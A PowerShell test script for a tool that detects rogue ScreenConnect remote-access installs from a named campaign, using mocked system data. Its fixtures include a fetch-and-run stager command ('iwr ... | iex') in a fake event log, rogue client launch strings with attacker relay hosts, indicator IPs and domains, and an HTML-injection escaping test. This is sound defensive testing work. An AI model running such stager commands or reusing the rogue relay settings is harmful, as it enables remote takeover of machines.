# Known-campaign indicators (SCKit / RelayTrap, 2026-11): per-instance warnings,
# the leftover / event-history check, and renamed copies in the 7045 history.
# Synthetic data only: a fake file tree (env vars point at it) and mocked
# task, DNS, network and event-log cmdlets. Nothing on the PC is changed.
[CmdletBinding()]
param()
$ErrorActionPreference = 'Stop'
$repoRoot = Split-Path -Parent $PSScriptRoot
$tokens = $null; $errors = $null
$ast = [System.Management.Automation.Language.Parser]::ParseFile((Join-Path $repoRoot 'detect-remote-access.ps1'), [ref]$tokens, [ref]$errors)
if (@($errors).Count) { throw "detect-remote-access.ps1 does not parse: $($errors[0].Message)" }
foreach ($name in @('Test-AnyLike','Get-ScIdentifier','Get-ScParamCandidate','Get-ScParameterPair','ConvertFrom-ScParamBlob','Test-ScLaunchBlob','Test-ScLaunchString','Get-ScParamBlobRank','Find-ScParamBlob','Get-LaunchExePath','Get-Sha256Hex','Get-ConnectionsForPids','Get-FileFacts','Invoke-ScreenConnectModule',
                    'Get-ScIndicators','Get-ScHexIds','Test-ScHostInList','Get-ScInstanceWarnings','Invoke-ScCampaignCheck')) {
    $f = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] -and $n.Name -eq $name }, $true)
    if (-not $f) { throw "function $name not found" }
    . ([scriptblock]::Create($f.Extent.Text))
}
foreach ($var in @('$ScKnownKeys', '$script:BlobRegex', '$DefaultIndicatorsJson')) {
    $assign = $ast.Find({ param($n) $n -is [System.Management.Automation.Language.AssignmentStatementAst] -and $n.Left.Extent.Text -eq $var }, $true)
    if (-not $assign) { throw "assignment $var not found" }
    . ([scriptblock]::Create($assign.Extent.Text))
}
function Write-Log { param([string]$Message, [string]$Color) }

$failures = 0
function Check {
    param([string]$Name, [bool]$Ok)
    if ($Ok) { Write-Host "PASS: $Name" } else { Write-Host "FAIL: $Name"; $script:failures++ }
}
function Codes { param($W) return @($W | ForEach-Object { $_.Code }) }

$ind = Get-ScIndicators -OverridePath ''
Check 'built-in indicator list parses' ($ind.name -and @($ind.rogueClientIds).Count -ge 2 -and $ind.Source -eq 'built-in list')
Check 'indicator folder path has one backslash after JSON parsing' (@($ind.folders)[0] -eq '%ProgramData%\RelayTrap')

# --- Get-ScHexIds / Test-ScHostInList --------------------------------------
Check 'hex id from a renamed service name' ((@(Get-ScHexIds @('Windows Update Agent (DE362A425905BCC4)')) -join ',') -eq 'de362a425905bcc4')
Check 'no hex id in an ordinary name' (@(Get-ScHexIds @('Spooler', 'C:\Windows\System32\spoolsv.exe')).Count -eq 0)
Check 'subdomain of a listed host matches' (Test-ScHostInList 'sc.payproofkit.com' $ind.relayHosts)
Check 'look-alike host does not match' (-not (Test-ScHostInList 'notpayproofkit.com' $ind.relayHosts))
Check 'trailing dot and case are ignored' (Test-ScHostInList 'NEWNEWNEW.GOTDNS.ORG.' $ind.relayHosts)

# --- Per-instance warnings --------------------------------------------------
function New-Inst {
    param([hashtable]$P)
    $i = [ordered]@{ Key = 'k'; Identifier = $null; ServiceName = $null; ServiceDisplayName = $null; ServiceState = 'Running'; ServiceStartMode = 'Auto'
                     ServiceImagePath = $null; InstallDir = $null; MainExe = $null; File = $null; RelayHost = 'instance-abc-relay.screenconnect.com'
                     AllParams = [ordered]@{}; CustomProperties = [ordered]@{}; Connections = @() }
    foreach ($k in $P.Keys) { $i[$k] = $P[$k] }
    return $i
}
$legit = New-Inst @{ Key = 'aaaa1111bbbb2222'; Identifier = 'aaaa1111bbbb2222'; ServiceName = 'ScreenConnect Client (aaaa1111bbbb2222)' }
Check 'customer-owned cloud instance gets no warnings' (@(Get-ScInstanceWarnings $legit $ind @($legit)).Count -eq 0)

$rogue = New-Inst @{ Key = '2588ef5c15954b10'; Identifier = '2588ef5c15954b10'; ServiceName = 'ScreenConnect Client (2588ef5c15954b10)' }
Check 'published rogue client id is High' ((Codes (Get-ScInstanceWarnings $rogue $ind @($rogue))) -contains 'RogueClientId')

$renamed = New-Inst @{ Key = 'renamed:svc:x'; ServiceName = 'Windows Update Agent (de362a425905bcc4)'; ServiceDisplayName = 'Windows Update Agent'
                       MainExe = 'C:\ProgramData\Windows Update Agent (de362a425905bcc4)\UpdateConnect.ClientService.exe'; RelayHost = '007.from-ak.com' }
$c = Codes (Get-ScInstanceWarnings $renamed $ind @($renamed))
Check 'rogue id found in a renamed service name' ($c -contains 'RogueClientId')
Check 'Windows-like service name is flagged' ($c -contains 'SystemLookalikeName')
Check 'Nov 13 wave relay host is High' ($c -contains 'IocRelay')

$tagged = New-Inst @{ Key = 't'; AllParams = [ordered]@{ e = 'Access'; c = 'Exploited529' } }
Check 'c=Exploited<N> tag is High' ((Codes (Get-ScInstanceWarnings $tagged $ind @($tagged))) -contains 'ExploitedTag')
$taggedCustom = New-Inst @{ Key = 't2'; CustomProperties = [ordered]@{ Custom1 = 'ExploitedNOTUSA' } }
Check 'Exploited tag in a custom property is High' ((Codes (Get-ScInstanceWarnings $taggedCustom $ind @($taggedCustom))) -contains 'ExploitedTag')
$notTag = New-Inst @{ Key = 't3'; CustomProperties = [ordered]@{ Custom1 = 'Not Exploited' } }
Check 'the word Exploited later in a value is not a tag' (-not ((Codes (Get-ScInstanceWarnings $notTag $ind @($notTag))) -contains 'ExploitedTag'))

$ipRelay = New-Inst @{ Key = 'ip'; RelayHost = '185.99.255.28' }
Check 'published relay IP is High' ((Codes (Get-ScInstanceWarnings $ipRelay $ind @($ipRelay))) -contains 'IocRelay')
$otherIp = New-Inst @{ Key = 'ip2'; RelayHost = '203.0.113.5' }
$c = Codes (Get-ScInstanceWarnings $otherIp $ind @($otherIp))
Check 'other bare IP relay is Review, not High' ($c -contains 'IpRelay' -and -not ($c -contains 'IocRelay'))
$dyn = New-Inst @{ Key = 'dyn'; RelayHost = 'support.ddns.net' }
Check 'dynamic-DNS relay is Review' ((Codes (Get-ScInstanceWarnings $dyn $ind @($dyn))) -contains 'DynamicDnsRelay')
$conn = New-Inst @{ Key = 'conn'; Connections = @([pscustomobject]@{ RemoteAddress = '155.94.150.39'; RemotePort = 443 }) }
Check 'live connection to a published IP is High' ((Codes (Get-ScInstanceWarnings $conn $ind @($conn))) -contains 'IocConnection')

$stopped = New-Inst @{ Key = 'own'; Identifier = 'own'; ServiceName = 'ScreenConnect Client (1111222233334444)'; ServiceState = 'Stopped'; ServiceStartMode = 'Manual' }
$takeover = New-Inst @{ Key = 'other'; Identifier = 'other'; ServiceName = 'ScreenConnect Client (5555666677778888)'; ServiceState = 'Running' }
Check 'own client stopped + Manual beside a running one is flagged' ((Codes (Get-ScInstanceWarnings $stopped $ind @($stopped, $takeover))) -contains 'StoppedBesideAnother')
Check 'a stopped client on its own is not flagged' (-not ((Codes (Get-ScInstanceWarnings $stopped $ind @($stopped))) -contains 'StoppedBesideAnother'))
Check 'the running one is not flagged as stopped' (-not ((Codes (Get-ScInstanceWarnings $takeover $ind @($stopped, $takeover))) -contains 'StoppedBesideAnother'))

# --- indicators.json override ----------------------------------------------
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('scc-ind-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
try {
    $ovr = Join-Path $tmp 'indicators.json'
    '{ "name": "Test list", "asOf": "2099-01-01", "rogueClientIds": ["0123456789abcdef"] }' | Set-Content -LiteralPath $ovr -Encoding UTF8
    $o = Get-ScIndicators -OverridePath $ovr
    Check 'indicators.json next to the script replaces the list' ($o.name -eq 'Test list' -and $o.Source -eq $ovr)
    'not json' | Set-Content -LiteralPath $ovr -Encoding UTF8
    Check 'unreadable indicators.json falls back to the built-in list' ((Get-ScIndicators -OverridePath $ovr).Source -eq 'built-in list')

    # --- Campaign check on a fake tree -------------------------------------
    $saved = @{ SystemDrive = $env:SystemDrive; windir = $env:windir; ProgramData = $env:ProgramData }
    $root = Join-Path $tmp 'drive'
    $env:SystemDrive = $root; $env:windir = Join-Path $root 'Windows'; $env:ProgramData = Join-Path $root 'ProgramData'
    foreach ($d in @('Windows\Temp', 'Windows\System32\drivers\etc', 'ProgramData', 'Users\Public', 'Users\bob\AppData\Local\Temp', 'Users\bob\Downloads')) {
        New-Item -ItemType Directory -Path (Join-Path $root $d) -Force | Out-Null
    }
    "# comment`r`n127.0.0.1 localhost" | Set-Content -LiteralPath (Join-Path $root 'Windows\System32\drivers\etc\hosts')

    $script:MockTasks = @(); $script:MockDns = @(); $script:MockConn = @(); $script:MockEvents = @{}
    function Get-ScheduledTask { [CmdletBinding()] param() return $script:MockTasks }
    function Get-DnsClientCache { [CmdletBinding()] param() return $script:MockDns }
    function Get-NetTCPConnection { [CmdletBinding()] param() return $script:MockConn }
    function Get-WinEvent {
        [CmdletBinding()] param([hashtable]$FilterHashtable, [int]$MaxEvents)
        $k = [string]$FilterHashtable.LogName
        if ($script:MockEvents.ContainsKey($k)) { return $script:MockEvents[$k] }
        # Same error id as the real cmdlet when a log has no matching events.
        $PSCmdlet.ThrowTerminatingError((New-Object System.Management.Automation.ErrorRecord ((New-Object System.Exception 'No events were found that match the specified selection criteria.')), 'NoMatchingEventsFound,Microsoft.PowerShell.Commands.GetWinEventCommand', 'ObjectNotFound', $null))
    }
    function New-Ev { param($Msg, $ProcId = 4242, $Path = '') [pscustomobject]@{ Message = $Msg; ProcessId = $ProcId; TimeCreated = [datetime]'2026-11-11T18:00:00Z'; Properties = @($null, $null, $null, $null, [pscustomobject]@{ Value = $Path }) } }

    & {
        function Test-Path { param($LiteralPath) $LiteralPath -like '*PortProxy' }
        function Get-ChildItem {
            param($LiteralPath,[switch]$Recurse)
            if ($LiteralPath -notlike '*PortProxy') { return }
            $rule = [pscustomobject]@{PSChildName='fixture'}
            $rule | Add-Member ScriptMethod GetValueNames { 'localhost/80' }
            $rule | Add-Member ScriptMethod GetValue { '203.0.113.5/443' }
            $rule
        }
        $lists = @(@{name='Other'},@{name='Hit';relayIps=@('203.0.113.5')})
        $multi = Invoke-ScCampaignCheck -Indicators $lists -Processes @() -ServiceInstallEvents @() -ToolDir $repoRoot
        $rules = @($multi.Findings | Where-Object Kind -eq 'Port forwarding rule')
        if ($rules.Count -ne 1 -or $rules[0].Level -ne 'High' -or $rules[0].Detail -notlike '*Hit*') { throw 'Port rule attribution failed' }
    }
    $clean = Invoke-ScCampaignCheck -Indicators $ind -Processes @() -ServiceInstallEvents @() -ToolDir $repoRoot
    $cleanHits = @($clean.Findings | Where-Object { $_.Level -ne 'Info' })
    Check 'clean fake PC: no findings' ($cleanHits.Count -eq 0)
    Check 'clean fake PC: files, tasks, hosts, DNS and connections were checked' ((@('scheduled tasks','folders and files','hosts file','DNS cache','network connections') | Where-Object { $clean.Checked -notcontains $_ }).Count -eq 0)
    Check 'a log with no events is not an error' (-not (@($clean.Errors) | Where-Object { $_ -match 'TaskScheduler|MsiInstaller|4104' }))

    # Plant the leftovers.
    New-Item -ItemType Directory -Path (Join-Path $root 'ProgramData\RelayTrap\trapbins\2588ef5c15954b10') -Force | Out-Null
    'x' | Set-Content -LiteralPath (Join-Path $root 'ProgramData\RelayTrap\trapbins\2588ef5c15954b10\RelayTrap.exe')
    'x' | Set-Content -LiteralPath (Join-Path $root 'Windows\Temp\sckit-run.bat')
    'x' | Set-Content -LiteralPath (Join-Path $root 'Users\bob\AppData\Local\Temp\sqlite3.exe')
    'x' | Set-Content -LiteralPath (Join-Path $root 'Users\bob\Downloads\Run-Lateral-Full.bat')
    'x' | Set-Content -LiteralPath (Join-Path $root 'Users\Public\RELAY-TRAP-PROOF.txt')
    "185.99.255.28 newnewnew.gotdns.org`r`n# 155.94.150.39 commented out" | Add-Content -LiteralPath (Join-Path $root 'Windows\System32\drivers\etc\hosts')
    $script:MockTasks = @([pscustomobject]@{ TaskName = 'TrapWatch'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'powershell.exe'; Arguments = '-File C:\ProgramData\RelayTrap\TrapWatch.ps1' }) },
                          [pscustomobject]@{ TaskName = 'GoogleUpdate'; TaskPath = '\'; Actions = @([pscustomobject]@{ Execute = 'GoogleUpdate.exe'; Arguments = '/ua' }) })
    $script:MockDns = @([pscustomobject]@{ Entry = 'sc.payproofkit.com'; Data = '155.94.150.39' }, [pscustomobject]@{ Entry = 'www.example.com'; Data = '93.184.216.34' })
    $script:MockConn = @([pscustomobject]@{ RemoteAddress = '185.241.211.197'; RemotePort = 80; State = 'Established'; OwningProcess = 900 })
    $script:MockEvents = @{
        'Microsoft-Windows-TaskScheduler/Operational' = @(New-Ev 'Task Scheduler: user "SYSTEM" registered Task Scheduler task "\TrapWatch"')
        'Application' = @((New-Ev 'Product: ScreenConnect Client (2588ef5c15954b10) -- Installation completed successfully.'),
                          (New-Ev 'Product: ScreenConnect Client (aaaa1111bbbb2222) -- Installation completed successfully.'),
                          (New-Ev 'Product: Google Chrome -- Installation completed successfully.'))
        'Microsoft-Windows-PowerShell/Operational' = @((New-Ev 'Creating Scriptblock text (1 of 1): iwr https://ns.mo7sen.dev/EadF.php?p=4 | iex'),
                                                       (New-Ev 'Creating Scriptblock text (1 of 1): iwr https://ns.mo7sen.dev/EadF.php?p=4 | iex' $PID),
                                                       (New-Ev 'Creating Scriptblock text (3 of 8): $DefaultIndicatorsJson = TrapWatch' 4243),
                                                       (New-Ev 'Creating Scriptblock text (2 of 8): TrapWatch payproofkit' 4244 (Join-Path $repoRoot 'detect-remote-access.ps1')))
    }
    $events7045 = @([pscustomobject]@{ TimeUtc = '2026-11-11 17:50:00'; Message = 'A service was installed in the system. Service Name: ScreenConnect Client (ed630cc2c873b091) Service File Name: "C:\x\ScreenConnect.ClientService.exe" "?e=Access&h=soxnewwork.homedns.org&p=81"' },
                    [pscustomobject]@{ TimeUtc = '2026-01-01 10:00:00'; Message = 'A service was installed in the system. Service Name: ScreenConnect Client (aaaa1111bbbb2222)' })
    $procs = @([pscustomobject]@{ Name = 'RelayTrap.exe'; ProcessId = 900; ExecutablePath = 'C:\ProgramData\RelayTrap\trapbins\x\RelayTrap.exe' },
               [pscustomobject]@{ Name = 'explorer.exe'; ProcessId = 1; ExecutablePath = 'C:\Windows\explorer.exe' })

    $r = Invoke-ScCampaignCheck -Indicators $ind -Processes $procs -ServiceInstallEvents $events7045 -ToolDir $repoRoot
    $high = @($r.Findings | Where-Object { $_.Level -eq 'High' })
    $kinds = @($high | ForEach-Object { $_.Kind })
    Check 'RelayTrap folder found' ($kinds -contains 'Folder')
    Check 'sckit-* temp leftover found' ($kinds -contains 'Temp leftover')
    Check 'payload files found by name (Downloads, Public, ProgramData)' (@($high | Where-Object { $_.Kind -eq 'Payload file' }).Count -ge 3)
    Check 'sqlite3.exe in a user Temp folder is Review' (@($r.Findings | Where-Object { $_.Level -eq 'Review' -and $_.Kind -like 'sqlite3*' }).Count -eq 1)
    Check 'TrapWatch task found, other tasks ignored' (@($high | Where-Object { $_.Kind -eq 'Scheduled task' }).Count -eq 1)
    Check 'RelayTrap.exe process found' ($kinds -contains 'Process')
    Check 'hosts file entry found, comment ignored' (@($high | Where-Object { $_.Kind -eq 'Hosts file' }).Count -eq 1)
    Check 'DNS cache entry found, other entries ignored' (@($high | Where-Object { $_.Kind -eq 'DNS cache' }).Count -eq 1)
    Check 'live connection found with its process' (@($high | Where-Object { $_.Kind -eq 'Live connection' -and $_.Detail -match 'RelayTrap.exe' }).Count -eq 1)
    Check 'rogue 7045 install found, own install ignored' (@($high | Where-Object { $_.Kind -like 'Service installed*' }).Count -eq 1)
    Check 'TrapWatch registration in the TaskScheduler log found' ($kinds -contains 'task registered (TaskScheduler 106)')
    Check 'rogue MSI install is High' (@($high | Where-Object { $_.Kind -like 'ScreenConnect install*' }).Count -eq 1)
    Check 'plain ScreenConnect MSI install is Info, other products ignored' (@($r.Findings | Where-Object { $_.Level -eq 'Info' }).Count -eq 1)
    $ps = @($r.Findings | Where-Object { $_.Kind -like 'PowerShell*' })
    Check 'stager script block found; own process, indicator lists and own scripts skipped' ($ps.Count -eq 1 -and $ps[0].Level -eq 'High')
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) {
        Check 'Security log without admin is reported as not checked, never as clean' ((@($r.Errors) -match 'Security 4698').Count -eq 1 -and $r.Checked -notcontains 'task created (Security 4698)')
    }

    # An event log that cannot be read is an error, never a silent clean.
    $script:MockEvents = @{}
    function Get-WinEvent { [CmdletBinding()] param([hashtable]$FilterHashtable, [int]$MaxEvents) throw (New-Object System.UnauthorizedAccessException 'Attempted to perform an unauthorized operation.') }
    $r = Invoke-ScCampaignCheck -Indicators $ind -Processes @() -ServiceInstallEvents @() -ToolDir $repoRoot
    Check 'unreadable event logs are listed as not checked' ((@($r.Errors) -match 'TaskScheduler 106|4104').Count -ge 2 -and $r.Checked -notcontains 'PowerShell script blocks (4104)')

    $env:SystemDrive = $saved.SystemDrive; $env:windir = $saved.windir; $env:ProgramData = $saved.ProgramData
} finally {
    if ($saved) { $env:SystemDrive = $saved.SystemDrive; $env:windir = $saved.windir; $env:ProgramData = $saved.ProgramData }
    Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
}

# --- Renamed copies in the 7045 history --------------------------------------
$target = @{ servicePatterns = @('ScreenConnect*'); pathPatterns = @(); uninstallPatterns = @(); processPatterns = @('ScreenConnect.*') }
$launch = '?e=Access&y=Guest&h=007.from-ak.com&p=88&s=11111111-2222-3333-4444-555555555555&k=AAAA&c=ExploitedNOTUSA'
$svcExe = 'C:\ProgramData\Windows Update Agent (de362a425905bcc4)\UpdateConnect.ClientService.exe'
$ev = [pscustomobject]@{ TimeUtc = '2026-11-13 16:12:00'; Message = ('A service was installed in the system. Service Name: Windows Update Agent (de362a425905bcc4) Service File Name: "' + $svcExe + '" "' + $launch + '" Service Type: user mode service') }
$plain = [pscustomobject]@{ TimeUtc = '2026-11-13 16:00:00'; Message = 'A service was installed in the system. Service Name: Spooler Service File Name: C:\Windows\spoolsv.exe' }
$r = Invoke-ScreenConnectModule -Services @() -Processes @() -UninstallEntries @() -Events @($ev, $plain) -Target $target -RawDir ''
$h = @($r.Historical)
Check 'removed renamed copy shows in the install history' ($h.Count -eq 1 -and $h[0].Note -match 'RENAMED' -and $h[0].Identifier -eq 'de362a425905bcc4')
$svc = [pscustomobject]@{ Name = 'Windows Update Agent (de362a425905bcc4)'; DisplayName = 'Windows Update Agent'; PathName = ('"' + $svcExe + '" "' + $launch + '"'); State = 'Running'; StartMode = 'Auto'; StartName = 'LocalSystem'; ProcessId = 0; Description = '' }
$r = Invoke-ScreenConnectModule -Services @($svc) -Processes @() -UninstallEntries @() -Events @($ev) -Target $target -RawDir ''
Check 'live renamed copy is an instance, not history' (@($r.Instances).Count -eq 1 -and @($r.Historical).Count -eq 0)
$i = @($r.Instances)[0]
$c = Codes (Get-ScInstanceWarnings $i $ind @($r.Instances))
Check 'the live Nov 13 copy gets rogue id, Exploited tag and relay warnings' (($c -contains 'RogueClientId') -and ($c -contains 'ExploitedTag') -and ($c -contains 'IocRelay'))

# --- report.html renders the warnings and the campaign section ---------------
$tmp = Join-Path ([IO.Path]::GetTempPath()) ('scc-ind-report-' + [guid]::NewGuid().ToString('N'))
New-Item -ItemType Directory -Path $tmp -Force | Out-Null
try {
    $fj = Join-Path $tmp 'findings.json'; $rp = Join-Path $tmp 'report.html'
    $doc = [ordered]@{
        ComputerName = 'Fixture'
        ScreenConnect = [ordered]@{ Instances = @([ordered]@{ Key = 'a'; Identifier = 'a'; RelayHost = 'relay.example'
                    Warnings = @([ordered]@{ Level = 'High'; Code = 'RogueClientId'; Text = 'ROGUE_FIXTURE <b>x</b>' }, [ordered]@{ Level = 'Review'; Code = 'IpRelay'; Text = 'REVIEW_FIXTURE' }) },
                [ordered]@{ Key = 'b'; Identifier = 'b'; RelayHost = 'own.example' })
            Historical = @(); ParseIssues = @(); InstallerFiles = @() }
        CampaignCheck = [ordered]@{ Name = 'SCKit fixture'; AsOf = '2026-12-10'; Source = 'built-in list'; InstanceCount = 2; MultipleClients = $true
            Findings = @([ordered]@{ Level = 'High'; Kind = 'Scheduled task'; Where = '\TrapWatch'; Detail = '<script>alert(1)</script>'; TimeUtc = $null },
                         [ordered]@{ Level = 'Info'; Kind = 'ScreenConnect install (MsiInstaller)'; Where = 'Application log'; Detail = 'INSTALL_HISTORY_FIXTURE'; TimeUtc = '2026-11-11 17:50:00' })
            Checked = @('scheduled tasks'); Errors = @('task created (Security 4698): needs administrator') }
        OtherTargets = @()
    }
    [IO.File]::WriteAllText($fj, ($doc | ConvertTo-Json -Depth 10))
    & (Join-Path $repoRoot 'New-InvestigationReport.ps1') -FindingsJson $fj -OutputPath $rp | Out-Null
    $html = [IO.File]::ReadAllText($rp)
    Check 'report: High warning on the instance card' ($html.Contains('KNOWN CAMPAIGN INDICATOR') -and $html.Contains('ROGUE_FIXTURE'))
    Check 'report: Review warning on the instance card' ($html.Contains('CHECK THIS') -and $html.Contains('REVIEW_FIXTURE'))
    Check 'report: campaign section with the finding' ($html.Contains("id='campaign'") -and $html.Contains('TrapWatch'))
    Check 'report: more-than-one-client line' ($html.Contains('More than one ScreenConnect client'))
    Check 'report: install history listed apart' ($html.Contains('INSTALL_HISTORY_FIXTURE') -and $html.Contains('install history'))
    Check 'report: what was not checked is shown' ($html.Contains('Not checked:') -and $html.Contains('needs administrator'))
    Check 'report: campaign text is escaped' (-not $html.Contains('<script>alert(1)</script>') -and -not $html.Contains('<b>x</b>'))
    $doc.Remove('CampaignCheck')
    [IO.File]::WriteAllText($fj, ($doc | ConvertTo-Json -Depth 10))
    & (Join-Path $repoRoot 'New-InvestigationReport.ps1') -FindingsJson $fj -OutputPath $rp | Out-Null
    Check 'report: findings from an older detector (no CampaignCheck) still render, without the section' (-not ([IO.File]::ReadAllText($rp)).Contains("id='campaign'"))
} finally { Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue }

if ($failures -gt 0) { Write-Host "$failures check(s) failed"; exit 1 }
Write-Host 'All campaign indicator checks passed.'
exit 0
